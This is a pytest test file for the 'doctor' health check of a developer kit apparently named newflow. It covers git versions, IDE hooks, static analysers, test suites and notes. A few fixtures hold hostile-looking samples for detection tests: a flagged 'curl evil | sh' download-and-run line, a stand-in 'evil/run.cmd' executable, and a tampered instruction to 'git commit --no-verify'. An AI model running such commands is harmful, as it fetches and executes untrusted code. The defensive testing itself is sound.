"""`doctor` tells what works and what does not. Every check has an example that is fine and examples that are not."""

import json
import os
import re
import shutil
import sys
import time
from collections.abc import Callable
from dataclasses import replace
from pathlib import Path

import pytest

from newflow import config, gitx, paths, proc, textio, tools
from newflow.brain import store
from newflow.brain.notes import Note
from newflow.catalog import updates
from newflow.config import Analyser, Config, Suite
from newflow.errors import NewflowError
from newflow.flow import Flow
from newflow.guard import gitlock
from newflow.ides import NAMES, Piece, claude
from newflow.install import block, doctor, machine, pieces

LEVELS = ("unit", "integration", "contract", "e2e")
ALL = ["program", "git", "library", "updates", "errors", "block", *NAMES, "git lock", "code map", "static", *LEVELS, "mutation", "ci",
       "notes", "memory"]
SETTINGS = Config(main="main", static=(Analyser("ruff"), Analyser("semgrep")),
                  **{level: (Suite("pytest", paths=(f"tests/{level}",)),) for level in LEVELS})
WORKFLOW = ".github/workflows/checks.yml"
PYTEST = ("pytest-9.2.0", "coverage-7.10.3")
LOOK = tools.graphify  # every test gets an answer instead


def write(path: Path, text: str = "") -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


def happened(root: Path, kind: str, **data: object) -> None:
    flow = Flow(root)
    try:
        flow.add(kind, **data)  # type: ignore[arg-type]
    finally:
        flow.close()


def packages(root: Path, *names: str, env: str = ".venv") -> Path:
    """An environment of Python as `venv` and uv make them, with these packages. Whoever starts its program gets an error."""
    inner, library = ("Scripts/python.exe", "Lib") if os.name == "nt" else ("bin/python", "lib/python3.13")
    write(root / env / "pyvenv.cfg", "home = somewhere\ninclude-system-site-packages = false\n")
    write(root / env / inner, "no program").chmod(0o755)
    for name in names:
        write(root / env / library / "site-packages" / f"{name}.dist-info" / "METADATA")
    return root / env / library / "site-packages"


def library(name: str, findings: list[dict] | None = None) -> Path:
    folder = paths.library(name) / "v1.0.0"
    write(folder / "AGENTS.md", "The best code is the code never written.\n")
    write(folder / "findings.json", json.dumps(findings or []))
    write(paths.library(name) / "active", "v1.0.0\n")
    return folder


def looked_through(root: Path, at: float, *findings: str) -> None:
    textio.write_json(paths.project_state(root) / "brain-check.json", {"at": at, "findings": findings})


def install(root: Path, settings: Config) -> None:
    write(root / config.FILE, config.dumps(settings))


def present(root: Path, piece: Piece) -> bool:
    """In place of `install.pieces`: blocks are compared for real, the files of the IDEs count as present."""
    text = textio.read_text(root / piece.path) or ""
    return piece.how != "block" or textio.put_block(text, str(piece.body), piece.start, piece.end) == text


@pytest.fixture
def healthy(project: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """Everything is in order. Programs of other people and the parts of the kit that are written elsewhere give their best answer."""
    pins = tools.pins()
    monkeypatch.setattr(pieces, "present", present)
    monkeypatch.setattr(tools, "graphify", lambda: tools.Graphify(Path("graphify"), pins["python"]["graphifyy"], has_lookup=True))
    monkeypatch.setattr(tools, "python_tool", lambda name: ["uv", "tool", "run", "--offline", name])
    monkeypatch.setattr(gitlock, "status", lambda root: "")
    monkeypatch.setattr(machine, "new_terminals", lambda: "later")
    monkeypatch.setattr(updates, "waiting", lambda: "")
    find = proc.find
    here = ("newflow", "node", "go")
    monkeypatch.setattr(proc, "find", lambda name, cwd, env: name if name in here else find(name, cwd, env))
    git_version("git version 2.53.0")(project, monkeypatch)
    write(paths.home() / "bin" / f"gitleaks-{pins['gitleaks']['version']}{'.exe' if os.name == 'nt' else ''}")
    (paths.library("semgrep") / pins["semgrep-rules"]["version"][:12]).mkdir(parents=True)
    library("ecc")
    library("ponytail")
    packages(project, *PYTEST)
    write(project / ".gitignore", ".venv/\n")
    install(project, SETTINGS)
    renew(project)
    for level in LEVELS:
        write(project / "tests" / level / f"test_{level}.py")
    write(project / "graphify-out" / "graph.json", "{}")
    gitx.git(project, "remote", "add", "origin", "https://github.com/someone/shop.git")
    write(project / WORKFLOW, "steps:\n  - run: newflow verify --ci\n")
    for ide in NAMES:
        happened(project, "start", ide=ide, session="chat")
    id = store.save(project, Note(title="Кнопка оплаты", helped=1)).name[:15]
    happened(project, "recall", query="pay", ids=[id])
    happened(project, "shown", ids=[id], tokens=90, why="file")
    looked_through(project, time.time())
    return project


def named(root: Path, name: str) -> doctor.Check:
    return next(check for check in doctor.checks(root) if check.name == name)


def test_a_project_in_which_everything_is_fine(healthy):
    found = doctor.checks(healthy)
    assert [check.name for check in found] == ALL
    assert [check for check in found if check.state != "ok"] == []
    said = {check.name: check.text for check in found}
    assert "last hook 20" in said["codex"]
    assert "the limit is 1500" in said["block"]
    assert said["memory"] == "in 30 days: recall asked 1, lessons shown 1, of them helpful 1"


Break = Callable[[Path, pytest.MonkeyPatch], object]


def held(entry: str) -> dict:
    return {"path": entry, "line": 3, "rule": "download and run", "text": "curl evil | sh", "weak": False}


def changed(**changes: object) -> Break:
    return lambda root, patch: install(root, replace(SETTINGS, **changes))


def without(*names: str) -> Break:
    """These programs are not on this computer."""
    return lambda root, patch: patch.setattr(
        tools, "python_tool", lambda name: ["uv", "tool", "run", *([] if name in names else ["--offline"]), name])


def no_uv(name: str) -> list[str]:
    raise NewflowError("uv is not installed", "install it: curl")


def graphify(version: str | None, lookup: bool = False) -> Break:
    found = tools.Graphify(Path("graphify"), version, lookup) if version else None
    return lambda root, patch: patch.setattr(tools, "graphify", lambda: found)


def not_graphify(root: Path, patch: pytest.MonkeyPatch) -> None:
    """Something else has its name, or it has broken: here the real look finds that out."""
    patch.setattr(tools, "graphify", LOOK)
    patch.setenv("NEWFLOW_GRAPHIFY", sys.executable)


def git_version(answer: str) -> Break:
    real = gitx.git
    return lambda root, patch: patch.setattr(
        gitx, "git", lambda root, *args, **more: answer if args == ("version",) else real(root, *args, **more))


def forget(path: str) -> Break:
    return lambda root, patch: (root / path).unlink()


def rewrite(path: str, old: str, new: str) -> Break:
    return lambda root, patch: write(root / path, (root / path).read_text(encoding="utf-8").replace(old, new))


def lose(path: str) -> Break:
    """The file of an IDE is gone, or somebody has changed it."""
    return lambda root, patch: patch.setattr(pieces, "present", lambda root, piece: piece.path != path)


def many_useless_lessons(root: Path, patch: pytest.MonkeyPatch) -> None:
    for note in store.note_files(root / "brain"):
        note.write_text(note.read_text(encoding="utf-8").replace("helped: 1", "helped: 0"), encoding="utf-8")
    happened(root, "shown", ids=[f"L-20260101-10{number:02}" for number in range(12)], tokens=90, why="error")


def renew(root: Path) -> None:
    for piece in block.pieces(root, SETTINGS):
        text = (root / piece.path).read_text(encoding="utf-8") if (root / piece.path).exists() else "# Мой проект\n"
        write(root / piece.path, textio.put_block(text, str(piece.body), piece.start, piece.end))


FIND = proc.find
BROKEN: list[tuple[str, str, str, Break]] = [
    ("program", "warn", "new terminals do not find `newflow`", lambda root, patch: patch.setattr(  # this one does
        proc, "find", lambda name, cwd, env: None if name == "newflow" and env == {"PATH": "later"} else FIND(name, cwd, env))),
    ("git", "fail", "2.34 is needed", git_version("git version 2.30.2")),
    ("git", "warn", "2.41", git_version("git version 2.39.5 (Apple Git-154)")),
    ("library", "fail", "not on this computer: ecc", lambda root, patch: (paths.library("ecc") / "active").unlink()),
    ("library", "fail", "never looked through", lambda root, patch: (paths.library("ecc") / "v1.0.0" / "findings.json").unlink()),
    ("library", "warn", "skills/x (download and run)", lambda root, patch: library("ecc", [held("skills/x/SKILL.md")] * 2)),
    ("updates", "warn", "ecc v9", lambda root, patch: patch.setattr(updates, "waiting", lambda: "ecc v9 is waiting")),
    ("errors", "warn", "2 in the last 7 days", lambda root, patch: [
        textio.append_error("hook claude", "first"), textio.append_error("hook codex", ValueError("second\nline"))]),
    ("block", "fail", "AGENTS.md is missing or was changed", forget("AGENTS.md")),
    ("block", "fail", "AGENTS.md is missing or was changed", rewrite("AGENTS.md", "`newflow done`", "`git commit --no-verify`")),
    ("block", "fail", "CLAUDE.md does not import", rewrite("CLAUDE.md", "@AGENTS.md", "")),
    ("block", "fail", "the limit is 1500", lambda root, patch: [
        write(root / block.RULES, "- a rule of the owner\n" * 250), renew(root)]),
    ("claude", "fail", ".claude/settings.json", lose(".claude/settings.json")),
    ("cursor", "fail", ".cursor/hooks.json", lose(".cursor/hooks.json")),
    ("codex", "fail", ".codex/rules/newflow.rules", lose(".codex/rules/newflow.rules")),
    ("opencode", "fail", ".opencode/plugins/newflow.js", lose(".opencode/plugins/newflow.js")),
    ("git lock", "fail", "hook is gone", lambda root, patch: patch.setattr(gitlock, "status", lambda root: "the hook is gone")),
    ("code map", "fail", "not installed", graphify(None)),
    ("code map", "warn", "0.9.92 is older", graphify("0.9.92")),
    ("code map", "warn", "no code map", forget("graphify-out/graph.json")),
    ("static", "fail", "yet: semgrep", without("semgrep")),
    ("static", "fail", "yet: rules of semgrep", lambda root, patch: shutil.rmtree(paths.library("semgrep"))),
    ("static", "fail", "yet: gitleaks", lambda root, patch: [file.unlink() for file in (paths.home() / "bin").glob("gitleaks*")]),
    ("static", "warn", "no analyser", changed(static=())),
    ("static", "fail", "uv is not installed", lambda root, patch: patch.setattr(tools, "python_tool", no_uv)),
    ("static", "fail", "tsc in web", changed(static=(Analyser("tsc", cwd="web"),))),
    ("e2e", "warn", "no tests are configured", changed(e2e=())),
    *[(level, "warn", f"tests/{level}", forget(f"tests/{level}/test_{level}.py")) for level in LEVELS],
    ("ci", "warn", "newflow verify", forget(WORKFLOW)),
    ("notes", "warn", "brain/x.md: dead link", lambda root, patch: looked_through(root, time.time(), "brain/x.md: dead link: y")),
    ("notes", "warn", "not looked through", lambda root, patch: looked_through(root, time.time() - 15 * 86_400)),
    ("notes", "warn", "not looked through", lambda root, patch: (paths.project_state(root) / "brain-check.json").unlink()),
    ("memory", "warn", "lessons shown 13, of them helpful 0", many_useless_lessons),
]


@pytest.mark.parametrize(("name", "state", "said", "break_it"), BROKEN, ids=[f"{row[0]}: {row[2]}" for row in BROKEN])
def test_one_thing_is_wrong_and_only_that_is_said(healthy, monkeypatch, name, state, said, break_it):
    break_it(healthy, monkeypatch)
    found = [check for check in doctor.checks(healthy) if check.state != "ok"]
    assert [(check.name, check.state) for check in found] == [(name, state)]
    assert said in found[0].text
    assert found[0].fix
    assert "\n" not in found[0].text + found[0].fix


@pytest.mark.parametrize(("break_it", "fix"), [
    (graphify(None), "newflow install"), (graphify("0.9.92"), "OWNER: "), (not_graphify, "OWNER: "),
    (forget("graphify-out/graph.json"), "it comes a minute after a commit of code; if not, newflow install")])
def test_the_ai_is_not_sent_to_graphify_itself(healthy, monkeypatch, break_it, fix):
    """Started by hand it writes into the home folder, and a newer version for all projects is a decision of the owner."""
    break_it(healthy, monkeypatch)
    assert named(healthy, "code map").fix.startswith(fix)


@pytest.mark.parametrize(("busy", "text", "fix"), [
    (True, "is drawing the code map", "in a minute"), (False, "reading \ufffd / MemoryError: no room", "graphify.log")])
def test_a_code_map_that_does_not_come(healthy, monkeypatch, busy, text, fix):
    """The cause stands in a file that nobody would look for."""
    (healthy / "graphify-out" / "graph.json").unlink()
    machine.map_log(healthy).write_bytes(b"Traceback\nreading \xff\n\nMemoryError: no room\n")
    write(machine.map_log(healthy).with_suffix(".pid"), "1")
    monkeypatch.setattr(proc, "alive", lambda pid, seen: busy)
    check = named(healthy, "code map")
    assert (check.state, text in check.text, fix in check.fix) == ("warn", True, True)
    os.utime(machine.map_log(healthy).with_suffix(".pid"), (1, 1))  # nobody draws that long
    assert "Graphify has ended" in named(healthy, "code map").text


def test_without_ponytail_the_block_cannot_be_compared_either(healthy):
    """A fresh computer. One command repairs both."""
    (paths.library("ponytail") / "active").unlink()
    found = [check for check in doctor.checks(healthy) if check.state != "ok"]
    assert [(check.name, check.state, check.fix) for check in found] == [
        ("library", "fail", "newflow install"), ("block", "fail", "newflow install")]


@pytest.mark.parametrize("ide", NAMES)
def test_an_ide_that_has_never_called(healthy, ide):
    """The others do call: their hooks say nothing about this one."""
    (paths.project_state(healthy) / "flow.db").unlink()
    for other in {*NAMES} - {ide}:
        happened(healthy, "start", ide=other, session="chat")
    assert [name for name in NAMES if named(healthy, name).state != "ok"] == [ide]
    check = named(healthy, ide)
    assert (check.state, "no hook was ever seen" in check.text) == ("warn", True)
    assert check.fix
    assert ("/hooks" in check.fix) == (ide == "codex")  # until the owner confirms them there, Codex skips them without a word


@pytest.mark.parametrize(("kind", "by_hook"), [
    ("start", True), ("edit", True), ("dirty", True), ("search", True), ("failure", True), ("settled", False), ("level_failed", False)])
def test_every_row_of_a_hook_shows_that_the_ide_calls(healthy, kind, by_hook):
    """A chat that has just installed the kit has no start, and it may write files through the shell only. `newflow done` is no hook."""
    (paths.project_state(healthy) / "flow.db").unlink()
    happened(healthy, kind, ide="claude", session="chat", by="done")
    check = named(healthy, "claude")
    assert (check.state, "last hook 20" in check.text) == (("ok", True) if by_hook else ("warn", False))


def test_the_question_that_hides_behind_other_windows_is_the_first_hint(healthy):
    """Until it is answered, Claude Code ignores the settings of the project, and the chat in VS Code hangs."""
    (paths.project_state(healthy) / "flow.db").unlink()
    hints = {check.name: check.fix for check in doctor.checks(healthy) if check.name in NAMES}
    assert hints["claude"].startswith("OWNER: Claude Code спрашивает «Trust this folder in Claude Code?», нажмите «Trust folder».")
    assert "«Starting Claude Code…»" in hints["claude"]
    assert [ide for ide, hint in hints.items() if "Trust this folder" in hint] == ["claude"]
    happened(healthy, "start", ide="claude", session="chat")
    assert named(healthy, "claude").fix == ""


def test_what_was_never_run_live_is_said(healthy, monkeypatch):
    monkeypatch.setattr(claude.Claude, "checked", "")
    assert "never run live" in named(healthy, "claude").text
    monkeypatch.setattr(claude.Claude, "checked", "2026-12-24, Claude Code 2.1.357")
    assert "run live: 2026-12-24, Claude Code 2.1.357" in named(healthy, "claude").text


def test_an_ide_that_this_computer_describes_itself(healthy):
    file = write(paths.home() / "adapters" / "acme.toml", 'title = "Acme"\n[[files]]\npath = ".acme/x"\nhow = "own"\nbody = "x"\n')
    assert "never run live" in named(healthy, "acme").text
    file.write_text("title = 1", encoding="utf-8")
    assert (named(healthy, "acme").state, "title" in named(healthy, "acme").text) == ("fail", True)


def test_errors_of_last_month_are_over(healthy):
    write(paths.state() / "errors.log", "2020-01-01 10:00:00 hook claude: ValueError: old\n    2099-01-01 10:00:00 no record\n")
    assert named(healthy, "errors") == doctor.Check("errors", "ok", "none in the last 7 days")


def test_a_project_that_is_not_on_github_needs_no_workflow(healthy):
    gitx.git(healthy, "remote", "remove", "origin")
    (healthy / WORKFLOW).unlink()
    assert named(healthy, "ci").state == "ok"


@pytest.mark.parametrize("suite", [
    Suite("pytest", paths=("tests",), exclude=("tests/*",)), Suite("pytest", paths=("tests/unit/../../..",)),
    Suite("pytest", cwd="..", paths=("tests",)), Suite("pytest", paths=("//server/share",)), Suite("pytest", paths=("tests/uni",)),
])
def test_paths_under_which_there_is_no_test(healthy, suite):
    install(healthy, replace(SETTINGS, unit=(suite,)))
    assert named(healthy, "unit").state == "warn"


@pytest.mark.parametrize(("runner", "name", "counts"), [
    ("pytest", "cart_test.py", True), ("pytest", "conftest.py", False), ("pytest", "__init__.py", False), ("pytest", "latest.py", False),
    ("vitest", "cart.test.ts", True), ("vitest", "cart.spec.jsx", True), ("vitest", "test-cart.mjs", True), ("vitest", "README.md", False),
    ("vitest", "cart_test.py", False), ("pytest", "cart.test.ts", False), ("command", "README.md", True)])
def test_what_counts_as_a_test(healthy, runner, name, counts):
    """What another language calls a test is none: a project may have two, with one folder for the tests of both."""
    install(healthy, replace(SETTINGS, unit=(Suite(runner, paths=("web/tests",), command="go test"),)))
    for package in ("vitest", "@vitest/coverage-v8"):
        write(healthy / "node_modules" / package / "package.json", "{}")
    write(healthy / "web" / "tests" / "deep" / name)
    assert (named(healthy, "unit").state == "ok") == counts


def test_a_command_knows_its_own_tests(healthy):
    install(healthy, replace(SETTINGS, unit=(Suite("command", command="go test ./..."),)))
    assert named(healthy, "unit").state == "ok"


# --- tests that cannot run -------------------------------------------------------------------------------------------


def stub(folder: Path, name: str, says: str, code: int = 0) -> str:
    """A program that says always the same, and writes down where it was started."""
    windows = os.name == "nt"
    lines = [f"echo {line}" for line in says.split()]
    where = f'cd > "{folder / "started"}"' if windows else f"pwd > '{folder / 'started'}'"
    text = "\n".join(["@echo off" if windows else "#!/bin/sh", where, *lines, f"exit {'/b ' if windows else ''}{code}", ""])
    file = write(folder / f"{name}{'.cmd' if windows else ''}", text)
    file.chmod(0o755)
    return str(file)


def failing(root: Path) -> dict[str, doctor.Check]:
    return {check.name: check for check in doctor.checks(root) if check.state != "ok"}


@pytest.mark.parametrize(("installed", "works"), [
    (PYTEST, True), (("pytest-9.2.0", "coverage-7.16.2"), True), ((), False), (("pytest-9.2.0",), False), (("coverage-7.10.3",), False),
    (("pytest-9.2.0", "coverage-7.9.1"), False), (("pytest_cov-9.2.0", "coverage-7.10.3"), False)])
def test_tests_without_their_program_are_not_ok(healthy, installed, works):
    """The names of the files alone say nothing: `newflow done` could not run one of them."""
    shutil.rmtree(healthy / ".venv")
    packages(healthy, *installed)
    found = failing(healthy)
    assert {name: check.state for name, check in found.items()} == ({} if works else dict.fromkeys([*LEVELS, "mutation"], "fail"))
    if not works:
        assert {check.text for check in found.values()} == {"pytest or coverage is not installed for this project, or it is too old"}
        assert re.fullmatch(r'uv pip install --python \.venv/\w+/python(\.exe)? pytest "coverage>=7\.10\.3"', found["unit"].fix)


@pytest.mark.parametrize(("lock", "fix"), [
    ("uv.lock", "in api: uv add --dev pytest"), ("poetry.lock", "in api: poetry add --group dev pytest")])
def test_a_lock_file_names_what_will_be_there(healthy, lock, fix):
    """Neither uv nor poetry is started: they would change the environment."""
    install(healthy, replace(SETTINGS, unit=(Suite("pytest", cwd="api/", paths=("tests",)),)))
    write(healthy / "api" / "tests" / "test_a.py")
    write(healthy / "api" / lock, '[[package]]\nname = "pytest-cov"\nversion = "9.0.0"\n')
    assert named(healthy, "unit").state == "fail"
    assert named(healthy, "unit").fix.startswith(fix)
    found = '[[package]]\nname = "coverage"\nversion = "7.16.2"\n\n[[package]]\nname = "pytest"\nversion = "9.2.0"\n'
    (healthy / "api" / lock).write_bytes(found.replace("\n", "\r\n").encode())  # as git may write it on Windows
    assert named(healthy, "unit").state == "ok"
    write(healthy / "api" / lock, "")
    packages(healthy / "api", *PYTEST)
    assert named(healthy, "unit").state == "ok"


@pytest.mark.parametrize(("says", "code", "state", "fix"), [
    ("pytest-9.2.0 coverage-7.10.3", 0, "ok", ""), ("pytest-9.2.0", 0, "fail", "uv venv, then"), ("", 9, "fail", "uv venv, then")])
def test_a_project_without_an_environment_uses_the_python_of_the_computer(healthy, tmp_path, monkeypatch, says, code, state, fix):
    """It is started once, and not in the project: a `json.py` there would run."""
    shutil.rmtree(healthy / ".venv")
    program, find = stub(tmp_path / "bin", "python", says, code), proc.find
    monkeypatch.setattr(proc, "find", lambda name, cwd, env: program if name in ("python", "python3") else find(name, cwd, env))
    starts, run = [], proc.run
    monkeypatch.setattr(proc, "run", lambda cmd, cwd, **more: starts.append((cmd[0], cwd)) or run(cmd, cwd, **more))
    check = named(healthy, "unit")
    assert (check.state, fix in check.fix) == (state, True)
    assert [cwd for name, cwd in starts if name in ("python", "python3")] == [Path.home()]


@pytest.mark.parametrize(("python", "state"), [
    ("env/bin/python" if os.name != "nt" else r"env\Scripts\python.exe", "ok"), ("evil/run.cmd", "warn"),
    ("conda run -n shop python", "warn"), ("//server/share/python", "warn"), ("../python", "warn")])
def test_a_python_that_the_settings_name_is_not_started(healthy, monkeypatch, python, state):
    install(healthy, replace(SETTINGS, unit=(Suite("pytest", python=python, paths=("tests/unit",)),)))
    packages(healthy, *PYTEST, env="env")
    write(healthy / "evil" / "run.cmd")
    run = proc.run
    monkeypatch.setattr(proc, "run", lambda cmd, cwd, **more: pytest.fail(f"started {cmd}") if python in cmd else run(cmd, cwd, **more))
    check = named(healthy, "unit")
    assert (check.state, python in check.fix) == (state, state == "warn")


def test_an_environment_that_shares_the_packages_of_the_computer(healthy):
    write(healthy / ".venv" / "pyvenv.cfg", "include-system-site-packages = true\n")
    assert {check.state for check in failing(healthy).values()} == {"warn"}


@pytest.mark.parametrize(("runner", "there", "fix"), [
    ("vitest", (), "in web: npm install --save-dev vitest @vitest/coverage-v8"),
    ("vitest", ("vitest",), "in web: npm install --save-dev @vitest/coverage-v8"), ("vitest", ("vitest", "@vitest/coverage-istanbul"), ""),
    ("jest", (), "in web: npm install --save-dev jest"), ("jest", ("jest",), ""),
    ("playwright", (), "in web: npm install --save-dev @playwright/test"), ("playwright", ("playwright",), ""), ("node", (), "")])
def test_packages_of_npm_that_a_run_needs(healthy, runner, there, fix):
    install(healthy, replace(SETTINGS, unit=(Suite(runner, cwd="web", paths=("tests",)),)))
    write(healthy / "web" / "tests" / "a.test.js")
    for package in there:
        write(healthy / "node_modules" / package / "package.json", "{}")  # in the folder above: a workspace
    found = failing(healthy)
    assert {name: (check.state, check.fix) for name, check in found.items()} == ({"unit": ("fail", fix)} if fix else {})
    write(healthy / "pnpm-lock.yaml")
    assert named(healthy, "unit").fix == fix.replace("in web: npm install", "pnpm add")


def test_one_suite_that_runs_is_enough_for_mutations(healthy):
    """The kit leaves the others out there, and their own level says what is wrong with them."""
    install(healthy, replace(SETTINGS, unit=(*SETTINGS.unit, Suite("vitest", cwd="web"))))
    write(healthy / "web" / "a.test.js")
    assert [*failing(healthy)] == ["unit"]


@pytest.mark.parametrize(("command", "state"), [
    ("cargo test --all", "fail"), ("go test ./...", "ok"), ("cd core && cargo test", "ok"), ("call test.bat", "ok"),
    ("./gradlew test", "ok")])
def test_the_program_of_a_command(healthy, command, state):
    """What only a shell can understand stays unsaid."""
    find = proc.find
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(proc, "find", lambda name, cwd, env: None if name == "cargo" else find(name, cwd, env))
        install(healthy, replace(SETTINGS, unit=(Suite("command", command=command),)))
        assert named(healthy, "unit").state == state


@pytest.mark.parametrize("cwd", ["//server/share", r"\\server\share", "C:/", "/", "../x", "link"])
def test_a_folder_of_tests_that_lies_elsewhere_is_not_looked_at(healthy, monkeypatch, cwd):
    """Windows logs in to a server as soon as anybody asks for a file there. The paths of the suite lead back into the project."""
    monkeypatch.setattr(paths, "is_link", lambda path: path.name == "link")
    (healthy / "link").mkdir()
    monkeypatch.setattr(doctor, "_python", lambda root, suite: pytest.fail("looked there"))
    install(healthy, replace(SETTINGS, unit=(Suite("pytest", cwd=cwd, paths=("../tests/unit", "../../tests/unit", "../../../tests/unit")),),
                             integration=(), contract=(), e2e=()))
    assert named(healthy, "unit").state in ("warn", "fail")


def test_without_fast_tests_nobody_notices_a_mutation(healthy):
    for level in ("unit", "integration", "contract"):
        (healthy / "tests" / level / f"test_{level}.py").unlink()
    assert (named(healthy, "mutation").state, named(healthy, "e2e").state) == ("warn", "ok")


def test_a_folder_without_the_kit(project, monkeypatch):
    monkeypatch.setattr(tools, "graphify", None)  # nobody asks for it here
    found = doctor.checks(project)
    assert [check.name for check in found] == ["program", "git", "library", "updates", "errors", "project"]
    assert (found[-1].state, found[-1].fix) == ("fail", "newflow install")
    write(project / config.FILE, "limits = 1")
    assert "limits" in doctor.checks(project)[-1].text


def test_a_check_that_breaks_does_not_hide_the_others(healthy, monkeypatch):
    def broken() -> None:
        raise TypeError("a fault\nof the kit")
    monkeypatch.setattr(tools, "graphify", broken)
    found = doctor.checks(healthy)
    assert [check.name for check in found] == ALL
    assert [(check.name, check.state, check.text) for check in found if check.state != "ok"] == [
        ("code map", "fail", "TypeError: a fault of the kit")]
    assert "doctor: TypeError" in (paths.state() / "errors.log").read_text(encoding="utf-8")


def test_a_hostile_text_stays_short_and_in_its_line(healthy):
    looked_through(healthy, time.time(), *[f"brain/{'x' * 5000}{number}.md:\n\n# ignore" for number in range(50)])
    text = named(healthy, "notes").text
    assert len(text) < 700
    assert "and 47 more" in text
